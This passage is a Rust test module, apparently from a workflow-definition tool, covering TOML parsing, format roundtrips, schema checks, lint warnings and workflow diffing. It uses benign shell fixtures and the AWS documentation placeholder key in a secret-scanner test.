        assert_eq!(stats.rule_count, 2);
        assert_eq!(stats.shell_rules, 2);
        assert_eq!(stats.dependency_count, 1);
        assert!(stats.environments.contains(&"conda".to_string()));
        assert!(stats.environments.contains(&"docker".to_string()));
        assert!(stats.wildcard_names.contains(&"sample".to_string()));
    }

    #[test]
    fn format_roundtrip() {
        let config = WorkflowConfig::parse(sample_workflow()).unwrap();
        let formatted = format_workflow(&config);
        // The formatted output should be valid TOML that can be re-parsed
        let reparsed = WorkflowConfig::parse(&formatted).unwrap();
        assert_eq!(reparsed.workflow.name, config.workflow.name);
        assert_eq!(reparsed.rules.len(), config.rules.len());
    }

    /// Declarative `[config]` entries (`key = { default = … }`) populate the
    /// internal `config_meta` map. That map must never leak into formatted
    /// output: `config_meta` is not a .oxoflow top-level key, so a formatted
    /// workflow that emitted it would fail reparse with E017.
    #[test]
    fn format_omits_config_meta_and_output_reparses() {
        let src = r#"
[workflow]
name = "declarative"
version = "1.0.0"

[config]
threads = { default = 4, description = "thread count" }
results = "out"

[[rules]]
name = "step1"
output = ["{config.results}/done.txt"]
shell = "echo done > {config.results}/done.txt"
"#;
        let config = WorkflowConfig::parse(src).unwrap();
        assert!(
            !config.config_meta.is_empty(),
            "precondition: declarative entry populates config_meta"
        );
        let formatted = format_workflow(&config);
        assert!(
            !formatted.contains("config_meta"),
            "config_meta leaked into formatted output:\n{formatted}"
        );
        // The default survives as the runtime value for `{config.threads}`.
        assert!(formatted.contains("threads = \"4\""), "{formatted}");
        WorkflowConfig::parse(&formatted)
            .unwrap_or_else(|e| panic!("formatted declarative workflow must reparse: {e}"));
    }

    /// `format` output must be byte-identical across runs: WorkflowConfig has
    /// HashMap fields whose iteration order is process-random, and a flaky
    /// ordering makes the `--check` gate fail nondeterministically (it would
    /// flag formatted files as dirty and pass unformatted ones by luck).
    /// Mirrors `fingerprint_deterministic_regardless_of_hashmap_order` in
    /// config_impact.rs.
    #[test]
    fn format_output_deterministic_regardless_of_hashmap_order() {
        // ≥2 config keys is the minimum for observable shuffling.
        let src = r#"
[workflow]
name = "multi-config"
version = "1.0.0"

[config]
alpha = "a"
bravo = "b"
charlie = "c"
delta = "d"
echo = "e"
foxtrot = "f"

[defaults]
threads = 4

[[rules]]
name = "step1"
output = ["{config.results}/done.txt"]
shell = "echo {config.alpha} > {config.results}/done.txt"
"#;
        // A single process serializes the same HashMap iteration order every
        // time, so compare against the Value-sorted canonical form instead of
        // a second in-process run: the assertion is that direct struct
        // serialization and the canonical roundtrip agree byte-for-byte,
        // i.e. the HashMap order reached the output unchanged.
        let config = WorkflowConfig::parse(src).unwrap();
        let formatted = format_workflow(&config);
        let value = toml::Value::try_from(&config).unwrap();
        let canonical = toml::to_string_pretty(&value).unwrap();
        assert_eq!(
            formatted, canonical,
            "format output must equal the Value-sorted canonical form"
        );
        // And the canonical form must itself reparse to the same workflow.
        let reparsed = WorkflowConfig::parse(&canonical).unwrap();
        assert_eq!(reparsed.config.len(), 6);
        assert_eq!(reparsed.rules.len(), 1);
    }

    #[test]
    fn format_version_is_set() {
        let config = WorkflowConfig::parse(sample_workflow()).unwrap();
        let result = validate_format(&config);
        assert_eq!(result.format_version, FORMAT_VERSION);
    }

    #[test]
    fn validation_result_methods() {
        let config = WorkflowConfig::parse(sample_workflow()).unwrap();
        let result = validate_format(&config);
        assert!(!result.has_errors());
        assert!(result.errors().is_empty());
    }

    #[test]
    fn diagnostic_display() {
        let d = Diagnostic {
            severity: Severity::Error,
            message: "test error".to_string(),
            rule: Some("step1".to_string()),
            code: "E001".to_string(),
            suggestion: None,
            coercion_rule: None,
        };
        let s = format!("{}", d);
        assert!(s.contains("E001"));
        assert!(s.contains("error"));
        assert!(s.contains("step1"));
    }

    #[test]
    fn severity_ordering() {
        assert!(Severity::Info < Severity::Warning);
        assert!(Severity::Warning < Severity::Error);
    }

    // -- verify_schema tests -------------------------------------------------

    #[test]
    fn verify_schema_valid() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
        "#;
        let result = verify_schema(toml);
        assert!(result.valid);
        assert!(result.diagnostics.is_empty());
    }

    #[test]
    fn verify_schema_invalid_toml() {
        let result = verify_schema("this is not valid toml {{{");
        assert!(!result.valid);
        assert!(result.diagnostics.iter().any(|d| d.code == "S001"));
    }

    #[test]
    fn verify_schema_missing_workflow() {
        let toml = r#"
            [[rules]]
            name = "step1"
        "#;
        let result = verify_schema(toml);
        assert!(!result.valid);
        assert!(result.diagnostics.iter().any(|d| d.code == "S002"));
    }

    #[test]
    fn verify_schema_missing_workflow_name() {
        let toml = r#"
            [workflow]
            version = "1.0"
        "#;
        let result = verify_schema(toml);
        assert!(!result.valid);
        assert!(result.diagnostics.iter().any(|d| d.code == "S003"));
    }

    #[test]
    fn verify_schema_rule_missing_name() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            shell = "echo hi"
        "#;
        let result = verify_schema(toml);
        assert!(!result.valid);
        assert!(result.diagnostics.iter().any(|d| d.code == "S005"));
    }

    #[test]
    fn verify_schema_unknown_top_level_key() {
        let toml = r#"
            [workflow]
            name = "test"

            [custom_section]
            key = "value"
        "#;
        let result = verify_schema(toml);
        assert!(result.valid); // warnings don't make it invalid
        assert!(result.diagnostics.iter().any(|d| d.code == "S006"));
    }

    #[test]
    fn verify_schema_format_version_set() {
        let toml = r#"
            [workflow]
            name = "test"
        "#;
        let result = verify_schema(toml);
        assert_eq!(result.format_version, FORMAT_VERSION);
    }

    #[test]
    fn verify_schema_known_keys_no_warning() {
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            ref = "/ref.fa"

            [defaults]
            threads = 4

            [report]
            template = "default"
        "#;
        let result = verify_schema(toml);
        assert!(result.valid);
        assert!(!result.diagnostics.iter().any(|d| d.code == "S006"));
    }

    #[test]
    fn verify_schema_s006_matches_parser_whitelist() {
        // The S006 list IS the parser's E017 whitelist
        // (`config::TOP_LEVEL_KEYS`) — a hand-copied lint list once drifted
        // and flagged the documented `[[values]]` section (and `metadata`,
        // `references`, `reference_dir`, `webhook`) as unknown while they
        // parsed fine. Every whitelisted section must lint clean.
        let bodies: &[(&str, &str)] = &[
            ("values", "[[values]]\nname = \"v\"\nvalues = [\"a\"]"),
            ("metadata", "[metadata]\nS1 = { tissue = \"tumor\" }"),
            ("references", "[references]\ngenome = \"hg38\""),
            ("reference_dir", "[reference_dir]\npath = \"refs\""),
            ("webhook", "[webhook]\nurl = \"https://example.com\""),
        ];
        for (section, body) in bodies {
            let toml = format!(
                "[workflow]\nname = \"test\"\n\n{body}\n\n[[rules]]\nname = \"r\"\noutput = [\"o.txt\"]\nshell = \"echo hi\"\n"
            );
            let result = verify_schema(&toml);
            assert!(
                !result.diagnostics.iter().any(|d| d.code == "S001"),
                "test fixture for [{section}] must be valid TOML or the S006 assert below is vacuous: {result:?}",
                section = section
            );
            assert!(
                !result.diagnostics.iter().any(|d| d.code == "S006"),
                "documented section [{section}] must not be flagged unknown: {result:?}"
            );
        }
    }

    // -- check_format_version tests ------------------------------------------

    #[test]
    fn check_format_version_exact_match() {
        assert!(check_format_version("1.0"));
    }

    #[test]
    fn check_format_version_compatible() {
        assert!(check_format_version("1.1"));
        assert!(check_format_version("1.99"));
    }

    #[test]
    fn check_format_version_incompatible() {
        assert!(!check_format_version("2.0"));
        assert!(!check_format_version("0.9"));
    }

    // -- format_workflow new fields roundtrip tests ---------------------------

    #[test]
    fn format_roundtrip_with_when() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "conditional"
            output = ["out.txt"]
            shell = "echo hi"
            when = "config.enabled"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("when = \"config.enabled\""));
        let reparsed = WorkflowConfig::parse(&formatted).unwrap();
        assert_eq!(reparsed.rules[0].when.as_deref(), Some("config.enabled"));
    }

    #[test]
    fn format_roundtrip_with_retries() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "flaky"
            output = ["out.txt"]
            shell = "echo hi"
            retries = 3
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("retries = 3"));
        let reparsed = WorkflowConfig::parse(&formatted).unwrap();
        assert_eq!(reparsed.rules[0].retries, 3);
    }

    #[test]
    fn format_roundtrip_with_temp_and_protected_output() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            output = ["sorted.bam"]
            shell = "sort input > sorted.bam"
            temp_output = ["unsorted.bam"]
            protected_output = ["sorted.bam"]
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("temp_output"));
        assert!(formatted.contains("protected_output"));
        let reparsed = WorkflowConfig::parse(&formatted).unwrap();
        assert_eq!(reparsed.rules[0].temp_output, vec!["unsorted.bam"]);
        assert_eq!(reparsed.rules[0].protected_output, vec!["sorted.bam"]);
    }

    #[test]
    fn format_roundtrip_with_input_function() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "dynamic"
            output = ["out.txt"]
            shell = "process"
            input_function = "get_inputs"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("input_function = \"get_inputs\""));
        let reparsed = WorkflowConfig::parse(&formatted).unwrap();
        assert_eq!(
            reparsed.rules[0].input_function.as_deref(),
            Some("get_inputs")
        );
    }

    #[test]
    fn format_roundtrip_with_scatter() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "per_sample"
            input = ["{sample}.bam"]
            output = ["{sample}.vcf"]
            shell = "call {input}"

            [rules.scatter]
            variable = "sample"
            values = ["S1", "S2"]
            gather = "merge"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("[rules.scatter]"));
        assert!(formatted.contains("variable = \"sample\""));
        let reparsed = WorkflowConfig::parse(&formatted).unwrap();
        let scatter = reparsed.rules[0].scatter.as_ref().unwrap();
        assert_eq!(scatter.variable, "sample");
        assert_eq!(scatter.values, vec!["S1", "S2"]);
        assert_eq!(scatter.gather.as_deref(), Some("merge"));
    }

    #[test]
    fn format_roundtrip_with_includes() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[include]]
            path = "common/qc.oxoflow"
            namespace = "qc"

            [[include]]
            path = "align.oxoflow"

            [[rules]]
            name = "step1"
            shell = "echo hi"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("[[include]]"));
        assert!(formatted.contains("path = \"common/qc.oxoflow\""));
        assert!(formatted.contains("namespace = \"qc\""));
        let reparsed = WorkflowConfig::parse(&formatted).unwrap();
        assert_eq!(reparsed.includes.len(), 2);
        assert_eq!(reparsed.includes[0].namespace.as_deref(), Some("qc"));
    }

    #[test]
    fn format_retries_zero_not_emitted() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            shell = "echo hi"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(!formatted.contains("retries"));
    }

    // -- lint checks for new features ----------------------------------------

    #[test]
    fn lint_when_conditional_rule() {
        // The `when` key must be defined: an undefined one silently
        // disables the rule (evaluate_condition → false) — E005, the same
        // gate the run pre-execution check enforces (issue #142 H1).
        let toml = r#"
            [workflow]
            name = "test"
            description = "desc"
            author = "me"

            [config]
            enabled = "true"

            [[rules]]
            name = "step1"
            description = "conditional step"
            output = ["out.txt"]
            shell = "echo hi"
            when = "config.enabled"
            log = "step1.log"

            [rules.environment]
            conda = "env.yaml"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(result.valid);
    }

    #[test]
    fn lint_scatter_rule() {
        let toml = r#"
            [workflow]
            name = "test"
            description = "desc"
            author = "me"

            [[rules]]
            name = "per_sample"
            description = "scatter step"
            input = ["{sample}.bam"]
            output = ["{sample}.vcf"]
            shell = "call {input}"
            log = "per_sample.log"

            [rules.scatter]
            variable = "sample"
            values = ["S1", "S2"]

            [rules.environment]
            conda = "env.yaml"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(result.valid);
    }

    #[test]
    fn verify_schema_unknown_format_version() {
        let toml = r#"
            [workflow]
            name = "test"
            format_version = "99.0"
            [[rules]]
            name = "step1"
            shell = "echo hi"
        "#;
        let result = verify_schema(toml);
        assert!(result.diagnostics.iter().any(|d| d.code == "S007"));
    }

    #[test]
    fn diagnostic_with_suggestion() {
        let d = Diagnostic {
            severity: Severity::Warning,
            message: "missing description".to_string(),
            rule: Some("test".to_string()),
            code: "W003".to_string(),
            suggestion: Some("add description field".to_string()),
            coercion_rule: None,
        };
        let display = d.to_string();
        assert!(display.contains("hint: add description field"));
    }

    #[test]
    fn lint_very_high_threads_no_memory() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            threads = 64
            output = ["out.txt"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W009"));
    }

    #[test]
    fn lint_checkpoint_no_outputs() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "discover"
            shell = "find . -name '*.fastq'"
            checkpoint = true
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W010"));
    }

    #[test]
    fn lint_checkpoint_with_outputs_no_w010() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "discover"
            output = ["samples.txt"]
            shell = "find . -name '*.fastq' > samples.txt"
            checkpoint = true
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W010"));
    }

    // ---- W008: environment resolution chain -------------------------------------
    // W008 must mirror WorkflowConfig::resolve_environment (env_group →
    // rule.environment → defaults.environment): a rule that inherits a real
    // environment is NOT "using the system environment".

    #[test]
    fn lint_w008_silent_for_defaults_inherited_environment() {
        let toml = r#"
            [workflow]
            name = "test"

            [defaults]
            environment = { conda = "envs/base.yaml" }

            [[rules]]
            name = "step1"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat {input} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W008"),
            "rule inheriting [defaults] environment must not be told it uses the system environment"
        );
    }

    #[test]
    fn lint_w008_silent_for_env_group_membership() {
        let toml = r#"
            [workflow]
            name = "test"

            [env_groups.qc]
            conda = "envs/qc.yaml"

            [[rules]]
            name = "step1"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat {input} > {output}"
            env_group = "qc"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W008"),
            "rule with a defined env_group must not be told it uses the system environment"
        );
    }

    #[test]
    fn lint_w008_fires_when_nothing_resolves() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat {input} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            diagnostics.iter().any(|d| d.code == "W008"),
            "rule with no environment anywhere in the chain must still be flagged"
        );
    }

    #[test]
    fn secret_scanning_detects_aws_key() {
        let diags = scan_for_secrets("aws_access_key = AKIAIOSFODNN7EXAMPLE");
        assert!(!diags.is_empty());
        assert!(diags.iter().any(|d| d.message.contains("AWS")));
    }

    #[test]
    fn secret_scanning_clean_config() {
        let diags = scan_for_secrets("reference = /data/hg38.fa\nthreads = 8");
        assert!(diags.is_empty());
    }

    // ---- W043: empty env_group selected by a rule (issue #1220) -------------

    #[test]
    fn lint_w043_fires_for_a_rule_selecting_an_empty_env_group() {
        let toml = r#"
            [workflow]
            name = "test"

            [env_groups.qc]

            [[rules]]
            name = "step1"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat {input} > {output}"
            env_group = "qc"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w043 = diagnostics
            .iter()
            .find(|d| d.code == "W043")
            .expect("W043 for a rule selecting an empty env_group");
        assert_eq!(w043.rule.as_deref(), Some("step1"));
        assert_eq!(w043.severity, Severity::Warning, "{w043:?}");
    }

    #[test]
    fn lint_w043_silent_for_a_non_empty_env_group() {
        let toml = r#"
            [workflow]
            name = "test"

            [env_groups.qc]
            conda = "envs/qc.yaml"

            [[rules]]
            name = "step1"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat {input} > {output}"
            env_group = "qc"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W043"),
            "a populated env_group must not raise W043: {diagnostics:?}"
        );
    }

    // ---- W008: script/transform rules (issue #1486 C1) ---------------------

    #[test]
    fn lint_w008_fires_for_script_rule_without_environment() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "gen"
            input = ["in.txt"]
            output = ["out.txt"]
            script = "scripts/gen.py"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w008 = diagnostics
            .iter()
            .find(|d| d.code == "W008")
            .expect("a script rule with no environment runs in the bare system shell");
        assert_eq!(w008.rule.as_deref(), Some("gen"));
    }

    #[test]
    fn lint_w008_fires_for_transform_rule_without_environment() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "chunked"
            input = ["in.txt"]
            output = ["out.txt"]
            transform = { split = { by = "part", values = ["a", "b"] }, map = "echo {part} > {output}" }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w008 = diagnostics
            .iter()
            .find(|d| d.code == "W008")
            .expect("a transform rule with no environment runs in the bare system shell");
        assert_eq!(w008.rule.as_deref(), Some("chunked"));
    }

    #[test]
    fn lint_w008_silent_for_script_rule_with_environment() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "gen"
            input = ["in.txt"]
            output = ["out.txt"]
            script = "scripts/gen.py"
            environment = { conda = "envs/base.yaml" }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W008"),
            "a script rule declaring an environment must not raise W008: {diagnostics:?}"
        );
    }

    // ---- W044: GPU is not a local scheduling constraint (issue #1486 D1) ---

    #[test]
    fn lint_w044_fires_for_simple_gpu_declaration() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "train"
            input = ["in.txt"]
            output = ["model.pt"]
            shell = "python train.py"

            [rules.resources]
            gpu = 1
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w044 = diagnostics
            .iter()
            .find(|d| d.code == "W044")
            .expect("resources.gpu must warn that it is not locally enforced");
        assert_eq!(w044.rule.as_deref(), Some("train"));
        // Advisory: a cluster-targeted GPU workflow is legitimate, so this
        // must not trip `lint --strict`.
        assert_eq!(w044.severity, Severity::Info, "{w044:?}");
        assert!(
            w044.message.contains("metadata") && w044.message.contains("local"),
            "the warning must say GPU is metadata locally: {}",
            w044.message
        );
        assert!(
            w044.suggestion
                .as_deref()
                .is_some_and(|s| s.contains("resource_groups")),
            "the suggestion must name the enforced local mechanism: {w044:?}"
        );
    }

    #[test]
    fn lint_w044_fires_for_gpu_spec_declaration() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "train"
            input = ["in.txt"]
            output = ["model.pt"]
            shell = "python train.py"

            [rules.resources.gpu_spec]
            count = 2
            model = "A100"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            diagnostics.iter().any(|d| d.code == "W044"),
            "resources.gpu_spec.count > 0 must raise W044: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w044_silent_without_a_gpu_requirement() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "plain"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat {input} > {output}"

            [[rules]]
            name = "zero_gpu"
            input = ["in.txt"]
            output = ["zero.txt"]
            shell = "cat {input} > {output}"

            [rules.resources]
            gpu = 0
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W044"),
            "absent or zero GPU declarations must not raise W044: {diagnostics:?}"
        );
    }

    // ---- W045: declared script file does not exist (issue #1486 E2) --------

    #[test]
    fn lint_w045_missing_script_file_warns() {
        let dir = tempfile::tempdir().unwrap();
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "gen"
            output = ["out.txt"]
            script = "scripts/does_not_exist.py --out out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, Some(dir.path()));
        let w045 = diagnostics
            .iter()
            .find(|d| d.code == "W045")
            .expect("W045 for a missing script file");
        assert_eq!(w045.rule.as_deref(), Some("gen"));
        assert_eq!(w045.severity, Severity::Warning, "{w045:?}");
        assert!(
            w045.message.contains("scripts/does_not_exist.py"),
            "{w045:?}"
        );
        assert!(
            w045.suggestion
                .as_deref()
                .is_some_and(|s| s.contains("E025")),
            "the lint mirror names the validate error: {w045:?}"
        );
    }

    #[test]
    fn lint_w045_silent_for_a_present_script_file() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join("scripts")).unwrap();
        std::fs::write(dir.path().join("scripts/here.py"), "print('x')\n").unwrap();
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "gen"
            output = ["out.txt"]
            script = "scripts/here.py --out out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, Some(dir.path()));
        assert!(
            !diagnostics.iter().any(|d| d.code == "W045"),
            "a present script must not raise W045: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w045_requires_a_base_dir_and_skips_placeholders() {
        // Without a script base (web/bare-config callers) there is nothing
        // to resolve relative to; a placeholder path is resolved only at run
        // time. Both stay silent rather than guessing.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "gen"
            output = ["out.txt"]
            script = "scripts/{sample}.py"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        assert!(!lint_format(&config, None).iter().any(|d| d.code == "W045"));
        let dir = tempfile::tempdir().unwrap();
        assert!(
            !lint_format(&config, Some(dir.path()))
                .iter()
                .any(|d| d.code == "W045"),
            "a placeholder script path is not statically checkable"
        );
    }

    #[test]
    fn lint_w045_skips_dynamic_and_scratch_declarations() {
        // Review findings: a shell-expanded token ($PWD/…, ~/…, quotes) is
        // resolved by the shell, and a scratch rule's script anchors to the
        // run workdir — neither may be hard-checked from the workflow dir.
        let dir = tempfile::tempdir().unwrap();
        for script in [
            "$PWD/scripts/gen.sh",
            "~/scripts/gen.sh",
            "\"scripts/gen.sh\"",
            "python $PWD/scripts/gen.py",
            "python -m missing_module",
        ] {
            let toml = format!(
                "[workflow]\nname = \"test\"\n\n[[rules]]\nname = \"gen\"\noutput = [\"out.txt\"]\nscript = '{script}'\n"
            );
            let config = WorkflowConfig::parse(&toml).unwrap();
            assert!(
                !lint_format(&config, Some(dir.path()))
                    .iter()
                    .any(|d| d.code == "W045"),
                "dynamic/unsupported script '{script}' must not raise W045"
            );
        }

        let scratch = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "gen"
            output = ["out.txt"]
            scratch = true
            script = "scripts/missing.sh"
        "#;
        let config = WorkflowConfig::parse(scratch).unwrap();
        assert!(
            !lint_format(&config, Some(dir.path()))
                .iter()
                .any(|d| d.code == "W045"),
            "a scratch rule's script resolves against the run workdir"
        );
    }

    #[test]
    fn lint_w045_checks_placeholder_gated_rules() {
        // The same gate the E025 unit test pins: a wildcard mention means the
        // verdict is per-instance, so lint must not treat the rule as
        // statically skipped.
        let dir = tempfile::tempdir().unwrap();
        let toml = r#"
            [config]
            run = false

            [workflow]
            name = "test"

            [[rules]]
            name = "gen"
            when = "config.run && {sample} == 'x'"
            output = ["out.txt"]
            script = "scripts/missing.sh"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        assert!(
            lint_format(&config, Some(dir.path()))
                .iter()
                .any(|d| d.code == "W045" && d.rule.as_deref() == Some("gen")),
            "a placeholder-gated missing script must still warn W045"
        );
    }

    // ---- E007: depends_on references non-existent rule ----------------------

    #[test]
    fn validate_e007_depends_on_nonexistent_rule() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            depends_on = ["nonexistent"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        assert!(result.errors().iter().any(|d| d.code == "E007"));
    }

    #[test]
    fn validate_e007_depends_on_valid_rule_no_error() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "setup"
            shell = "echo setup"

            [[rules]]
            name = "step1"
            depends_on = ["setup"]
            shell = "echo step1"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.errors().iter().any(|d| d.code == "E007"));
    }

    // ---- E008: extends references non-existent rule --------------------------

    #[test]
    fn validate_e008_extends_nonexistent_rule() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            extends = "nonexistent"
            shell = "echo hello"
        "#;
        // Bypass WorkflowConfig::parse: load-path resolution rejects this
        // before validate_format runs. The validator still owns E008 for
        // callers that construct or deserialize a config directly.
        let config: WorkflowConfig = toml::from_str(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        assert!(result.errors().iter().any(|d| d.code == "E008"));
    }

    #[test]
    fn validate_e008_extends_valid_rule_no_error() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "base_rule"
            shell = "echo base"

            [[rules]]
            name = "step1"
            extends = "base_rule"
            shell = "echo step1"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.errors().iter().any(|d| d.code == "E008"));
    }

    // ---- W012: retries without retry_delay ----------------------------------

    #[test]
    fn lint_w012_retries_without_retry_delay() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "flaky"
            retries = 3
            output = ["out.txt"]
            shell = "curl http://example.com > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W012"));
    }

    #[test]
    fn lint_w012_retries_with_retry_delay_no_warning() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "flaky"
            retries = 3
            retry_delay = "10s"
            output = ["out.txt"]
            shell = "curl http://example.com > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W012"));
    }

    // ---- W013: on_failure without retries -----------------------------------

    #[test]
    fn lint_w013_on_failure_without_retries() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            on_failure = "echo failed"
            output = ["out.txt"]
            shell = "process data"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W013"));
    }

    #[test]
    fn lint_w013_on_failure_with_retries_no_warning() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            retries = 2
            on_failure = "echo failed"
            output = ["out.txt"]
            shell = "process data"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W013"));
    }

    // ---- W014: depends_on references unknown rule ---------------------------

    #[test]
    fn lint_w014_depends_on_unknown_rule() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            depends_on = ["ghost"]
            output = ["out.txt"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W014"));
    }

    #[test]
    fn lint_w014_depends_on_known_rule_no_warning() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "setup"
            shell = "echo setup"

            [[rules]]
            name = "step1"
            depends_on = ["setup"]
            output = ["out.txt"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W014"));
    }

    // ---- diff_workflows tests -----------------------------------------------

    #[test]
    fn diff_identical_workflows() {
        let config = WorkflowConfig::parse(sample_workflow()).unwrap();
        let diffs = diff_workflows(&config, &config);
        assert!(diffs.is_empty());
    }

    #[test]
    fn diff_added_rule() {
        let toml_a = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let toml_b = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            shell = "echo hello"

            [[rules]]
            name = "step2"
            shell = "echo world"
